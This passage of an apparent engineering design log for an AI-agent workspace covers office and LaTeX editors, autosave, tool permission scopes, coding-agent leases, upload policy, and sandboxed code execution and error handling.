the test read a streaming body twice), `src/hooks/__tests__/appTabs.test.ts`.
**B: autosave + undo.** Office autosaves park the spec/grid in
`metadata.draft` (`POST draft/`) and rebuild after 30 s of quiet (debounced
`spawn()`) or on any read needing the bytes (`ensure_rendered` on download,
export, copy, office grid and every vfs file access); the render goes through
the ordinary edit paths so one burst keeps one `app` version. A render moves
`updated_at` under the app, so it leaves `metadata.last_render` in its own
transaction — an etag from before the render still lands while nothing else
wrote, and any real overwrite clears drafts and closes that door. The door is
in `office_edit.is_stale`, so Ctrl+S, restore and import honour it too, and a
render writes only if its draft is still the stored one (row lock), so a draft
saved mid-render survives. A rename leaves `updated_at` alone: it is every
editor's etag, and a rename is not a content conflict. Text autosaves directly; the
Save button is gone everywhere, the bar shows Saving…/Saved, and a hide/close
flushes. Undo is a small coalescing stack in `lib/history.ts` for text, specs
and the sheet grid (Ctrl+Z/Y/Shift+Z, fields keep native keys); Univer,
TipTap and CodeMirror bring their own. Tests: `inference/tests/test_drafts.py`.
**C: Sheets on Univer.** `office/sheets.py` translates `.xlsx` to a Univer
`IWorkbookData` snapshot (values, formulas, styles, number formats, widths,
heights, merges, freeze, order, names) and applies one back onto the existing
workbook with openpyxl — charts and everything untouched survive; sheets
match by name, one rename renames. `office/formulas.py` grows the
`eval/office_files.py` evaluator (comparisons, IF/IFERROR/AND/OR/NOT,
CONCAT/&, text fns, TODAY, SUMIF/COUNTIF/AVERAGEIF, VLOOKUP/XLOOKUP, real
cycle detection; interpreted, never `eval`'d) and `eval/office_files.py`
re-exports it lazily so the benchmark and the app agree. `office/edit.py`
gains mid-sheet insert/delete (formula refs shifted in every sheet, merges
moved, `#REF!` for the deleted band), format, freeze and widths;
`read_workbook` (read, plan-safe) joins the `office` grant and CSV export plus
the office grid show calculated values. `SheetEditor` is a lazy Univer mount
(formula engine in a worker, dirty by normalised snapshot compare ignoring
`rev` and derived values) with CSV in the same grid saving back as values.
Tests: `inference/tests/test_formulas.py`, `test_sheets.py`.
**D: Docs on TipTap, Slides on the slide.** The document spec gains inline
`runs` plus `align` (old marker text still validates; both renderers draw
them; links are hand-built oxml; edge spaces need `xml:space="preserve"`).
`inference/importers.py` converts uploads to specs (best effort, labelled;
original upload stays version 1; images saved beside the file): `POST
import/`, `GET asset/` (spec-named paths only), image upload beside the doc.
`edit_document`/`edit_deck` (fileOps, sensitive, reversible) apply block/slide
ops through the same edit paths with `version_source='agent'`, converting
uploads first. Docs is a lazy TipTap page (`lib/docSpec.ts` converts TipTap
JSON both ways, pure and tested; the title renames the file); Slides edits
text on the slide itself (inputs in the slide's own type), drags thumbnails,
picks layout/theme, keeps a notes strip, and measures the presenter from its
container. Tests: `inference/tests/test_import.py`,
`src/lib/__tests__/docSpec.test.ts`.
**E: one preview, CodeMirror.** `PreviewFrame` (name, location, Open in
`<app>`, Download, Export ▸, Close) serves the Files pane, the dialog (now
portalled to the body at a fixed size) and the chat drawer. Previews are the
editors read-only (Univer `setEditable(false)`, TipTap `editable: false`,
DeckSlide with navigation). Markdown lists are context-proofed against the
chat container's own bullets and file previews clip at block boundaries.
CodeMirror 6 (lazy: per-extension languages, find/replace, brackets, indent,
own light/dark, Format JSON kept). **F: every file type.** pdf.js (lazy,
thumbnails/search/zoom/count, also the PDF Reader); legacy Office gets its
own types (never near the new-format code) and a sentence; TIFF/BMP/HEIC
convert server-side to cached PNGs; zips list (never serve) capped at 500;
ODF/RTF/email extract text; media that will not play says so; unknown types
name their extension and size. `manage.py retype_documents` repairs old rows.
Tests: `inference/tests/test_previews.py`,
`src/lib/__tests__/filePreview.test.ts`.

## H-052 · Every app has Share, Ask AI and a fuller toolbar; LaTeX is an app (2026-10-10)

Area: pattern  
Files: .tex/.bib/.sty/.cls, /, /p/:slug, EditorChrome.tsx, LatexEditor.tsx, components/files/ShareDialog.tsx, inference/pages.publish, inference/tests/test_regressions.py::TextFileContentIsStoredVerbatimTests, lib/apps.ts, lib/latex.ts, share.test.ts, src/lib/__tests__/latex.test.ts, test_published_pages.py::test_sharing_right_after_an_edit_shares_the_edit, textTools.test.ts

**Every app has Share, Ask AI and a fuller toolbar; LaTeX is an app (2026-10-10).**
The `AppBar` carries three buttons for the open file in every app — **Share**
(`components/files/ShareDialog.tsx`), **Ask AI** (opens a new chat whose box
already names the file by path, through `prefillNewChat`) and full screen — and
the File menu gained Share…, Open with and Details. Share makes a *published
page* (`pagesService.shareFile` → `inference/pages.publish`, kind `file`), so a
link is a **snapshot** and the dialog says so; it starts on the narrowest
audience (`link`), lists links already made for a file of that name with Stop
sharing, and offers "send a copy" through the device share sheet.
`pages.publish` now calls `drafts.ensure_rendered` first, because an office
autosave is parked as a draft and Share pressed inside that pause used to
snapshot the bytes from before the edit. `/p/:slug` shows shared text files
(including `.tex`) instead of only offering a download. **LaTeX** is a
workspace app (`lib/apps.ts`, `LatexEditor.tsx`): `.tex/.bib/.sty/.cls` are
`txt` in the backend (`utils._EXTENSION_TYPES`) and the app lists them by
extension. The page beside the source is a **reader, not a TeX build**
(`lib/latex.ts` parses structure — sections, lists, tables, floats, footnotes,
`\ref`/`\cite`, theorem blocks, `\newcommand`s — and hands every formula to
KaTeX with `trust: false`; nothing executes, nothing loads; what it could not
draw is listed, never dropped silently). The same preview serves the Files
pane and a shared page. All text apps now share one CodeMirror editor with a
toolbar API (`CodeMirrorApi`: undo/redo, find, go to line, wrap, insert) and
`ToolMenu`/`ViewSwitch` in `EditorChrome.tsx`. **A bug found on the way:**
`Document.save()` ran every `content_text` through `bleach.clean`, which for a
text file — where that text *is* the file — turned `&` into `&amp;`, `<` into
`&lt;` and deleted anything tag-shaped (LaTeX tables, `a && b`, whole HTML
pages). Text types now keep their text verbatim (only NUL is stripped);
extracted text from binaries is still sanitised. Tests:
`src/lib/__tests__/latex.test.ts`, `share.test.ts`, `textTools.test.ts`,
`inference/tests/test_regressions.py::TextFileContentIsStoredVerbatimTests`,
`test_published_pages.py::test_sharing_right_after_an_edit_shares_the_edit`.

## H-053 · Recently opened is a record, not a sort (2026-09-26)

Area: pattern  
Files: /apps, /pdfjs/, inference/recents.py, inference/tests/test_recents.py, src/hooks/__tests__/appTabs.test.ts, src/lib/__tests__/pdfView.test.ts, vite.config.ts

**Recently opened is a record, not a sort (2026-09-26).**
 "Recent" meant
`Document.updated_at` — recently *changed* — so a file read every morning never
rose, and open tabs lived only in `sessionStorage` and died with the window.
`inference/recents.py` adds `RecentFile` (one row per user+document:
`opened_at`, `open_count`, last `app`, and `view_state`, the small flat bag a
viewer keeps so a file reopens where it was left — the PDF's page and zoom) and
`AppSession` (one app's tab ids + active id). Readability is checked on the way
in *and* re-applied on the way out (trashed, unshared or eval-tree files drop
out without anyone deleting rows); everything is capped (100 rows, 20 tabs,
`view_state` ≤16 scalar keys/2 KB); `app` is a shape-checked label because the
catalogue is frontend code. Frontend: `useRecordOpen` in `AppWorkspace` and
`PreviewFrame` (app `preview`), "Jump back in" on `/apps`, "Recently opened"
on each app's welcome screen, and `useAppTabs` restores from the server only
when the browser tab has no list of its own and never writes before that
restore settles (else an empty first render wipes the saved session).
**The PDF reader was rebuilt with it**: one shared `workerPort` meant pdf.js
destroyed the cached worker when *any* document closed, so switching files or
a StrictMode remount broke the next PDF — it now uses `workerSrc` (a worker
per document); cmaps/standard fonts/iccs/JPX+JBIG2 wasm are served at
`/pdfjs/` by the `pdfjsAssets` plugin in `vite.config.ts` (scans were blank
without them); nginx maps `.mjs` explicitly because a module worker needs a JS
type. Continuous fitted scroll, lazy draw/release per page, canvas capped at
16 MP (iOS draws nothing above it), text layer, search highlight, password
prompt. Tests: `inference/tests/test_recents.py`,
`src/hooks/__tests__/appTabs.test.ts`, `src/lib/__tests__/pdfView.test.ts`.

## H-054 · The sandbox reads files through a second tool, not a second param

Area: pattern  
Files: /, chat/tests/test_sandbox_files.py, sandbox_service/tests/test_files.py

**The sandbox reads files through a second tool, not a second param
(2026-09-20).** `execute_python` is declared `read` so `plan` mode keeps
offering it (the plan critic computes there); a file-writing `plan` tool breaks
that mode's whole promise, so the bridge is `run_python_on_files`
(`requires="files"`, `effect="reversible"`) over the same `sandbox.engine`.
`arun_code(code, files=, collect=)` on both engines, base64 legs on the sidecar
protocol, a confined `open` + ephemeral cwd in the dev fallback. Inputs resolve
through the caller's `FileScope`, outputs save into its write folder and never
overwrite (a taken name becomes `name (2).ext`, the office rule). The grant is
`codeExecution`; the scope comes from `fileAccess`, so `build_file_scope` builds
for `fileOps`/`office`/`codeExecution` and the toolbox withholds the new tool
with no scope. Tests: `sandbox_service/tests/test_files.py`,
`chat/tests/test_sandbox_files.py`.

## H-055 · A specialist is a template with a contract and a pack to install it

Area: pattern  
Files: /, /runs, agents/gallery/, agents/tests/test_install_pack.py, test_gallery.py

**A specialist is a template with a contract and a pack to install it
(2026-09-20).** `analyst` (code + files + office), `slides` (files + office +
web) and `writer` (files + office + rag) in `agents/gallery/`, all
`read_all_write_own`/`auto` with `outputContract: files` — `{summary, files}`,
so a run answers with paths and `/runs` renders file cards rather than prose
mentioning paths. `SubAgent.template_slug` (`orchestrator.0024`) makes `POST
/api/orchestrator/templates/install-pack/` (`{"pack": "office"}` →
`{installed, skipped}`) idempotent; requirement-bearing templates are listed as
"needs setup", never half-installed. Chat's rule 8 carries the routing in
place: one file yourself, a multi-step job via a specialist passing findings by
file. Tests: `agents/tests/test_install_pack.py` (idempotent, skips, ownership);
`test_gallery.py` covers the new templates by construction.

## H-056 · A third axis: which tools (2026-09-20)

Area: pattern  
Files: /

**A third axis: which tools (2026-09-20).** The grant says *whether*, the scope
says *which rows*, and `agent_context['toolScope']` says **which tools** — a
list of built-in names, empty meaning everything the grants unlock (the default
every scope here takes, because the field arrives after the agents that
predate it). It exists because the toolbox grew: an orchestrator holding six
grants carried every tool in them into every turn, and a model picks worse from
a longer list. It is validated against `GRANT_TOOLS` so a name no grant can
unlock is a 400 rather than a dead entry on a screen that implies otherwise, it
can only ever narrow, and it never touches `ALWAYS_AVAILABLE`/`RETRIEVAL_TOOLS`
— an agent that may not keep its own plan is not narrower, only more forgetful.
MCP tools stay out of it: their names are minted at runtime by a third party,
which is the question `connector_scope` already answers per connection.

## H-057 · A fourth axis: how each tool may be used (2026-09-21)

Area: pattern  
Files: /, agents/tests/test_tool_permissions.py, src/lib/__tests__/toolPermissions.test.ts

**A fourth axis: how each tool may be used (2026-09-21).**
`agent_context['toolPermissions']` is `{tool_name: allow|ask|deny}` per
subagent — the autonomy ladder was one dial for the whole agent, so freeing
one noisy tool meant freeing everything and tightening one dangerous tool
meant interrogating the user about all of them. Same closed world as the
third axis (built-ins only, unknown/MCP/infra names are 400, empty means
today's behaviour), enforced at both doors: `deny` withholds from
`allowed_names` and refuses in `dispatch` with its own reason (the grant
*is* held, so "was not granted" would send the owner to flip a dead
switch), while `ask`/`allow` only move the approval gate via
`permissions.apply_tool_permission_overrides` after the mid-run switch is
resolved — so they survive a switch. They never widen past the grants
(`allow` on an ungranted tool stays unoffered), never touch the policies
(which return False for built-ins anyway), and flow parent → worker
most-restrictive-wins in `invoke_subagent`, or delegation becomes a way
around your own rules. Builder renders tri-state rows over the same
`grantedTools` memo as `toolScope` and prunes stale entries at save.
Tests: `agents/tests/test_tool_permissions.py`,
`src/lib/__tests__/toolPermissions.test.ts`.

## H-058 · A coding team is a roster, a lead, and leases (2026-09-22)

Area: pattern  
Files: /, agents/playbooks/code/*.md, agents/tests/test_code_scopes.py, agents/tests/test_install_pack.py::CodePackTests, workspaces/leases.py, workspaces/tests/test_leases.py, workspaces/tests/test_stale_write.py

**A coding team is a roster, a lead, and leases (2026-09-22).** The `code`
pack installs seven coding templates plus the `coding-lead` that orchestrates
them — scout, architect, implementer, test-writer, debugger, the existing
reviewer, and the integrator, the only role holding commit/push/PR — each with
its own tools, autonomy, contract (`code_plan` for the architect, `patch` for
the workers) and playbooks (`agents/playbooks/code/*.md`, shipped as code
because templates travel without ids). Two new per-agent limits follow the
existing grant/scope pattern: `writePaths` (which files) and `commandScope`
(test | lint | build | run | install | any, resolved against
`CodeProject.commands`), both empty-means-unrestricted and both intersected
parent → worker most-restrictive-wins — where `None` is unrestricted and `()`
is "may write nothing", because disjoint restrictions intersecting to
"unrestricted" would widen exactly the runs refused. Writing takes a
`CodeLease` (`workspaces/leases.py`): claims are leased atomically at dispatch
and implicitly at write, overlap is refused naming the holder, and leases
release on every terminal path plus the recovery sweep. The real guarantee is
the stale-write guard — `ws_read` returns the sha256 into the run's read set
and `ws_edit`/`ws_apply_patch` refuse what changed since, so a change from
another worker, the editor or a checkout is caught even when its notice was
missed. Decisions from §11: shared tree with leases (not worktrees), 3 workers
(`MAX_CODE_WORKERS`), implementer `auto` inside its claims, strongest model
for the lead, pack card with the roster under it in Explore. Tests:
`agents/tests/test_code_scopes.py`, `workspaces/tests/test_leases.py`,
`workspaces/tests/test_stale_write.py`, `agents/tests/test_install_pack.py::CodePackTests`.

## H-059 · A lead dispatches without waiting (2026-09-22)

Area: pattern  
Files: agents/tests/test_code_dispatch.py, cancel/, chat/tools/tasks.py, runs/<id>/steer|autonomy/

**A lead dispatches without waiting (2026-09-22).** `invoke_subagent` blocks
until every worker ends, so a lead using it has no turn in which to react.
`chat/tools/tasks.py` splits starting from waiting: `start_tasks` leases
claims, opens each worker's log and spawns its run detached, returning handles
immediately (deps unfinished, batch-overlapping claims, missing claims for a
writer, and a fourth concurrent worker are all refused with the reason);
`wait_tasks` returns on the first event — done, failed, paused for approval, a
C3 file-change line, or timeout with progress. `task_status` snapshots leases
held and spend; `steer_task` posts into the worker's mailbox;
`stop_task` cancels the detached task (leases release, changes stay); and
`revert_task` (`sensitive`) restores `git checkout --` for tracked edits and
removes worker-created files, refusing anything someone else changed since.
Workers run depth+1 with a narrowed toolbox (no `subAgents`, so depth stays 1
for code), the spend share divided up front, and the write set narrowed to
scope ∩ claims — a claim outside the lead's scope writes nothing rather than
widening past it. The panel's per-worker buttons reach the same three verbs
over HTTP, addressed by execution rather than by agent
(`runs/<id>/steer|autonomy/`, and `cancel/` falls back to the detached cancel
for code tasks). Tests: `agents/tests/test_code_dispatch.py` (including the
lead-plus-two-stub-workers frame test the plan demands).

## H-060 · A file change tells whoever read it (2026-09-22)

Area: pattern  
Files: chat/tests/test_steering.py::NoticeTests, workspaces/awareness.py, workspaces/tests/test_awareness.py

**A file change tells whoever read it (2026-09-22).** `_record_change` writes
the `CodeChange` row and then asks `workspaces/awareness.py` who is affected:
every live run whose read set holds the path or whose task claims cover it
(except the writer), told through the steering mailbox as a `notice` — drained
on the same edge but rendered as a `system` context message, never a user
turn, coalesced per path so three edits arrive as one line. The lead is always
told as one compact `wait_tasks` event, and may re-steer a worker whose target
changed shape. Correctness never rests on delivery: the stale-write guard
holds even when a notice is missed, and the bus (`code:<project_id>`) is the
same event the UI consumes, so there is no second copy. Tests:
`workspaces/tests/test_awareness.py`, `chat/tests/test_steering.py::NoticeTests`.

## H-061 · The plan panel watches the team (2026-09-22)

Area: pattern  
Files: /, /runs, components/orchestration/PlanPanel.tsx, lib/planStream.ts, src/lib/__tests__/planStream.test.ts

**The plan panel watches the team (2026-09-22).** `task_update` /
`lease_update` / `code_change` frames publish to the lead's sink (chat SSE
carries them as `data:` frames with no transport change) and `output_data`
gains `tasks`, so `/runs` redraws the lanes after the fact the way it redraws
todos and charts. `usePlanStream` + `lib/planStream.ts` hold lanes, locks and
changes beside `useChatStream` (worker heartbeats must never re-render the
transcript); `components/orchestration/PlanPanel.tsx` is a sticky right rail
on chat and `/runs` and a bottom sheet behind a progress pill on phones, with
per-lane Steer / Ask… / Stop / Open-run actions and elapsed timers in a leaf
component. When a run has tasks the transcript shows a "Plan updated (4/9)"
pill focusing the panel instead of repeating the list; chats without
delegation use the plan dock (next paragraph). Todo items carry optional
`owner`/`task_id` (ignored by `render`, so old lists read identically).
Tests: `src/lib/__tests__/planStream.test.ts`.

## H-062 · A plan shows how it changed, not just where it is (2026-09-26)

Area: pattern  
Files: /, chat/tests/test_todos.py::TransparencyTests, components/plan/PlanView.tsx, lib/planView.ts, src/lib/__tests__/planView.test.ts

**A plan shows how it changed, not just where it is (2026-09-26).**
`update_todos` replaces the whole list, so the latest list alone made a step
dropped unfinished look exactly like progress. Now: `todos.record_revision`
keeps every distinct revision in `metadata.todo_history` (cap
`MAX_REVISIONS`, the **original plan is never trimmed**), which rides onto the
saved message and `output_data`; `todos_update` frames carry `revision`.
Items take an optional `note` — required in the tool's wording for `blocked`,
accepted-but-named when missing (a refusal would leave the old list
standing) — and `render` feeds it back as `(blocked: why)`. Each tool-call
trace entry carries `step`, the item `doing` when the batch was planned
(`todos.current_step`; `update_todos` itself is not filed). Frontend:
`lib/planView.ts` (pure, vitest) matches revisions by normalised text — no
ids, by design, so a reworded step reads as dropped + added — and tags
`added` (not in the original), `dropped` (removed unfinished), `removed`
(removed after done). One component draws it everywhere,
`components/plan/PlanView.tsx` (reasons, per-step actions, "Plan history");
`PlanDock` pins it above the composer (it used to stream inside the reply
and scroll away), `PlanSummary` is the one-liner on saved replies, and
`PlanPanel`/`/runs` render the same view. `TodoPanel` is deleted. Tests:
`chat/tests/test_todos.py::TransparencyTests`,
`src/lib/__tests__/planView.test.ts`.

## H-063 · A worker's approval names the worker (2026-09-22)

Area: pattern  
Files: —

**A worker's approval names the worker (2026-09-22).** HITL rows opened by a
detached task carry its label, task id and title (stamped into
`input_data` at launch), and `describe_call` renders them — "Implementer #2
(task t3: add retry) wants to run …" — passed in, never looked up. The `code`
pack installs with per-template overrides (`overrides: {slug:
{autonomy, writePaths, commandScope, …}}`) through the same serializer the
builder saves through, and the builder chat proposes the three new knobs
(`writePaths`, `commandScope`, `playbooks`).

## H-064 · Evaluation for the team (2026-09-22)

Area: pattern  
Files: CODING_AGENTS_PLAN.md

**Evaluation for the team (2026-09-22).** The seven guardrail cases in
`CODING_AGENTS_PLAN.md` §9 are covered deterministically — leases, stale
writes, scopes, dispatch, awareness, recovery, command scope — each pinned in
the unit file named above rather than in paid model runs, because the
coordination refusals need a live workspace engine this environment does not
configure. What the benchmark harness gains is the grader the team suite will
need: `code_changes_within` (every `CodeChange` inside the task's claims,
populated by the runner from the execution) plus `code-lead` /
`code-implementer` bench agents. `work-code-team` itself — fixture repo, three
repeats, scored against `repo-assistant` alone — is defined in the plan and
still needs a workspace engine and the paid-runs go-ahead before it runs.

## H-065 · Six tools, and the two that spend money ask first (2026-09-20)

Area: pattern  
Files: chat/tests/test_new_tools.py

**Six tools, and the two that spend money ask first (2026-09-20).**
`download_file` (a URL the user named, kept as their file — the gap that made
"use the image from this page" impossible), `render_pdf` (the same blocks
`render_document` takes, because a `.docx` is what you edit and a `.pdf` is
what you send), `edit_workbook` (append rows and set cells while keeping the
formatting, charts and formulas nobody named — `edit_file`'s argument one
format up), `render_diagram` (boxes and arrows as data, laid out left-to-right
here: Mermaid would need a headless browser, and a model hand-authoring SVG
draws a different picture every time), `extract_data` (the extraction engine,
which had schemas, confidence and a review queue reachable only from its own
page) and `notify_user` (an unattended run's only way to say "this needs you";
capped per run so a loop cannot turn the feed into a log). `generate_image` is
now **`sensitive`**: a generation is billed per call, and a model that decides
to make four variations has spent four times what was asked for. Audio and
video generation stay off the tool surface deliberately — they cost far more
per call than anyone asking for them expects. Tests:
`chat/tests/test_new_tools.py`.

## H-066 · Keep the file, admit the gap (2026-09-20)

Area: pattern  
Files: /, chat/tests/test_attachment_types.py, inference/tests/test_file_types.py

**Keep the file, admit the gap (2026-09-20).** Uploads were an allow-list of
seven readable formats, so the library was smaller than the platform: an agent
could *write* a `.xlsx` its owner could not *upload*, `.pptx` was refused
outright, and `.docx`/`.xlsx` attached to a chat message extracted to an empty
string while the UI showed an attachment. Now uploads are **allowed by default
and refused by exception** — native executables only (`BLOCKED_MIME_TYPES`), on
the reasoning that bytes here are inert (nothing executes an upload, downloads
are `as_attachment`, the sandbox runs the model's code and not the file) and
the one thing a shared library must not become is a malware channel. What the
platform cannot read it *keeps*: `file_type='other'`, no extracted text, and
`run_python_on_files` is how a rare format gets opened — which is why
`vfs.is_binary` now asks what a type is *not* (`TEXT_FILE_TYPES`), so those
bytes reach the sandbox as bytes. The default file type moved from `txt` to
`other` for the same reason the `.docx` bug existed: reading an unknown binary
as UTF-8 put zip noise in the search index, and an empty index entry is the
honest one. `.xlsx`/`.pptx` extractors were added on both doors (uploads and
chat attachments). Tests: `inference/tests/test_file_types.py`,
`chat/tests/test_attachment_types.py`.

## H-067 · Outputs and hands: pages, images, a browser (2026-09-20)

Area: pattern  
Files: /p/:slug, Backend/docs/SPECIALIST_AGENTS_PLAN.md, browsing/engine.py, chat/tests/test_browser.py, chat/tests/test_media.py, inference/pages.py, inference/tests/test_published_pages.py

**Outputs and hands: pages, images, a browser (2026-09-20).** Phases 5–7 of
`Backend/docs/SPECIALIST_AGENTS_PLAN.md`, each a grant-gated tool module so a new
"agent" is a gallery template rather than code. **Pages** (`publish_page`,
`inference/pages.py`): one write path for the API and the tool; a snapshot, not
a pointer; `link < platform < public`, default `platform`; every refusal the
same 404; HTML rendered at `/p/:slug` in an iframe sandboxed *without*
`allow-same-origin` under a no-network CSP, so a published page never runs with
this origin. An unattended run may publish only `link`. **Images**
(`generate_image`): the Imagine OpenRouter path, saved into the file scope so a
deck embeds it by path; `irreversible` because it spends money, and its cost is
read back from the `AgentStep.result` it already writes (`runtime._tool_costs`)
— no new column, resume-safe for the reason the turn rollup is. Unpriced is
*estimated*, never free. **Browser** (`browse_page`, `browser_act`,
`browsing/engine.py`): a remote Chromium behind `BROWSER_ENGINE` (`none` by
default — the tools are then not offered at all). Steps are data for one fixed
script over five verbs; nothing a model writes runs as JavaScript. Acting is
scoped by `agent_context['browserDomains']`, and **empty means read-only** — the
reverse of the older scopes, because no agent predates this one. Tests:
`inference/tests/test_published_pages.py`, `chat/tests/test_media.py`,
`chat/tests/test_browser.py`.

## H-068 · A feature that passes every test and reaches nobody (2026-09-04)

Area: pattern  
Files: /runs, chat/tests/test_turn_output_e2e.py

**A feature that passes every test and reaches nobody (2026-09-04).** The todo
list was built, streamed as an event and stored on the message — and no
component rendered it, so the whole feature was invisible while six suites
reported green. Each unit test covered one hop (tool → side effect → graph
state → metadata), which is exactly the arrangement that lets a chain pass
everywhere and connect nowhere. `chat/tests/test_turn_output_e2e.py` is the
answer: it drives the real graph and asserts on the two things a client
actually consumes — the events emitted, and the metadata left behind. It found
a real one immediately (a chat file write pauses for approval, since
`write_file` is in `SENSITIVE_TOOLS`; that is now pinned rather than
accidental, because `sensitive_tools_for` resolves the agent runtime's default
`ask` autonomy from the same list and clearing the tool flag would silently
stop every agent asking before it writes). Three surfaces followed: `TodoPanel`
and `ChartArtifact` in the transcript, the same two on `/runs` — which needed
`output_data` to carry `charts` and `todos`, because a run's metadata dies with
the graph and an agent that charted its findings was drawing for nobody — and
`render_chart` joining `ALWAYS_AVAILABLE`, on the same terms as `update_todos`:
it writes nothing, reaches nothing, and the drawing happens in the reader's
browser.

## H-069 · A file the agent wrote is a card, not a sentence (2026-09-19)

Area: pattern  
Files: /, /Agents/, /Chat/, /documents?doc=<id>, /runs, chat/tests/test_file_cards.py, chat/turn/agent.py::_on_file, components/files/FilePreview.tsx, lib/vfsPath.ts, src/lib/__tests__/filePreview.test.ts, src/lib/__tests__/vfsPath.test.ts

**A file the agent wrote is a card, not a sentence (2026-09-19).** The only
trace of a written file used to be whatever path the model chose to repeat in
prose. `chat/turn/agent.py::_on_file` turns every `write_file`/`edit_file`
result into `meta['files']` (one entry per `document_id`, updated in place;
`created` survives later edits; edits keep capped before/after text for a
diff), streamed as `files_update` and carried onto `output_data['files']` for
`/runs`. The card links by **id**, the one locator the file browser accepts —
`/documents?doc=<id>`. Paths in prose are linked too (`lib/vfsPath.ts`), but
only under `/Chat/` and `/Agents/`, and they resolve by **walking** folders one
`foldersService.list` hop at a time, mirroring `vfs._folder_at`, so no route
ever accepts a path. Inside a `FilePreviewProvider` (chat, runs) a plain click
opens a side drawer instead of navigating. Every surface previews through one
body, `components/files/FilePreview.tsx`, and draws code through one
`CodeView` (highlight.js core + registered grammars, a lazy chunk; plain text
first, colour when it lands, none past 150k chars). HTML files render in a
frame **stricter than `HtmlArtifact`** — empty `sandbox` plus a CSP refusing
all network — because a previewed file may be someone else's shared upload.
Tests: `chat/tests/test_file_cards.py`, `src/lib/__tests__/vfsPath.test.ts`,
`src/lib/__tests__/filePreview.test.ts`.

## H-070 · Steering had no way in

Area: pattern  
Files: —

**Steering had no way in.** The mailbox, the queue, the node and both HTTP
endpoints existed; nothing in the frontend called them, so a person could not
steer anything. `handleSend` returned early while a turn was running, which
meant typing mid-turn did nothing at all. It now routes to
`chatService.steer`, and the composer's send button carries two meanings while
busy — with text it queues a steer, empty it stops the run — expressed at the
call site because four other screens share `SendButton` and none of them can
steer. `queued` and `dropped` are shown beside it: `dropped` is non-zero only
on overflow, and an instruction someone believes was accepted and that vanished
is the failure the queue exists to prevent.

## H-071 · What a fan-out trims stays reachable

Area: pattern  
Files: agents/tests/test_delegation.py::TrimmedAnswersStayReachableTests, chat/tools/tool_output.py::spill

**What a fan-out trims stays reachable.** Worker answers have been capped since
delegation existed — per worker, then proportionally across the fan-out — but
the cut text was simply *gone*: the notice said "[trimmed to N characters]",
the parent had paid for a whole worker run it could only partly see, and the
only way to the rest was to delegate the same task again. `bound_results` now
archives the full answer through `chat/tools/tool_output.py::spill` (public for
this caller) and names the id, so `read_tool_output` fetches it — the same
promise that tool already keeps for oversized tool results, through the same
store and the same retention. It became async for this, and it stays
best-effort: an archive that fails produces a notice saying the text was *not
kept* rather than one naming an id nobody wrote, which is the rule curation
already follows with indexing off. Tests:
`agents/tests/test_delegation.py::TrimmedAnswersStayReachableTests`.

## H-072 · Async-Optional

Area: pattern  
Files: —

**Async-Optional:** `RUN_WORKFLOWS_ASYNC=True` in `.env` sends Imagine image generation and document extraction to Celery workers (the name is left over from the workflow product, which is gone). When `False` they run in the request cycle — useful for development and testing without Redis.

## H-073 · Safe Code Execution

Area: pattern  
Files: docs/SANDBOX_EXECUTION.md, sandbox/engine.py, sandbox_service/

**Safe Code Execution:** the `execute_python` tool runs in a hardened sidecar
container (`sandbox_service/`) in production — a separate image with numpy/pandas,
on an internal-only docker network (no egress), `cap_drop: ALL`, read-only root,
non-root user, memory/pids caps, plus per-run `setrlimit` + `killpg` and a
best-effort seccomp filter. Even a full interpreter breakout lands in a
throwaway container holding no secrets. Local dev with no sidecar falls back to
the weaker in-process AST engine. Engine selection: `sandbox/engine.py`. Design:
`docs/SANDBOX_EXECUTION.md`.

## H-074 · Credential Encryption

Area: pattern  
Files: credentials/

**Credential Encryption:** All API keys are AES-encrypted at rest using `CREDENTIAL_ENCRYPTION_KEY`. The `credentials/` app handles key storage and is a dependency for any node that calls external services.

## H-075 · Dual-Database

Area: pattern  
Files: DEPLOYMENT.md, docker-compose.ec2.yml, docker-compose.prod.yml, settings/base.py::_postgres_connection

**Dual-Database:** Development uses SQLite (`db.sqlite3`, WAL + `transaction_mode=IMMEDIATE`). Production uses PostgreSQL through Django's own psycopg 3 **pool** (`settings/base.py::_postgres_connection`) — no PgBouncer. `docker-compose.prod.yml` is what production runs (its SQLite/Celery predecessor `docker-compose.ec2.yml` was deleted 2026-09-19). `DEPLOYMENT.md` (repo root) covers deploying and the migration steps and type coercions needed (NUL chars, booleans, line endings).

## H-076 · Fail before you look busy

Area: pattern  
Files: agents/agent/runtime.py, agents/tests/test_agent_runtime.py::MissingCredentialTests, agents/tests/test_run_cancellation.py::CrashedTurnTests, chat/tests/test_account_errors.py, chat/tests/test_account_errors.py::ExplainProviderFailureTests, chat/turn/pipeline.py, chat/turn/runs.py::UNEXPECTED_FAILURE, lib/streamErrors.ts::describeStreamFailure

**Fail before you look busy:** a turn that cannot be paid for is reported, never performed. `chat/turn/pipeline.py` calls `llm.preflight()` before the first `STATUS` event and before the user message is persisted, so a missing credential raises `TurnError` while the screen is still empty. Provider failures are classified by `llm.classify_provider_error()`: 401/403 → `LLMAccessDenied`, 402 or insufficient-credit wording → `LLMQuotaExhausted` (both `LLMAccountError`), 410 or end-of-life wording → `LLMModelUnavailable`; everything else stays a transient error. The first three share the base `LLMUserActionable` — that, not `LLMAccountError`, is what callers catch to decide "raise, don't render". A retired model is deliberately *not* an account error: nothing is owed, so `agent_execute` answers 400 rather than 402. Every other provider failure reaches the user through `llm.explain_provider_failure()` (2026-09-28), never as the raw body: rate limit (with the provider's retry-after), context too long, a model that cannot use tools, a model not served (404 / "no endpoints"), a content refusal, overload, timeout (incl. the bare `error code: 504` OpenRouter sends in-stream after holding it ~60 s), an unreachable provider, any other 5xx and HTML error pages each get what happened and what to do. It reads OpenRouter's nested `metadata.raw` because the outer "Provider returned error" says nothing; an unrecognised short prose sentence is kept as the clue. The bodies in `chat/tests/test_account_errors.py::ExplainProviderFailureTests` are real ones from production. Two more doors say a sentence instead of a string: `chat/turn/runs.py::UNEXPECTED_FAILURE` for an exception nobody anticipated (the text stays in the log and `run.error`), and the frontend's `lib/streamErrors.ts::describeStreamFailure` for a request that failed in transport (a 502 during a deploy, "Failed to fetch", throttling, expired sign-in), which keeps any sentence the server wrote on purpose. Account errors propagate out of `agent.run_turn` as an `error` frame rather than being rendered as the assistant's reply — the old behaviour showed a spinner and then an apology in the model's voice for a problem only the user could fix. A transient provider failure that ends an agent run is **not** an answer either (2026-09-17): chat still shows the humanised sentence, but `Completion.error` carries it to `AgentState.provider_error` → `TurnResult.error`, and `run_agent` raises `AgentTurnFailed` so the run is recorded `failed` — the benchmark caught a run closed as `completed` whose answer was "⚠️ Upstream error from Alibaba: …" (`agents/tests/test_run_cancellation.py::CrashedTurnTests`). Agent 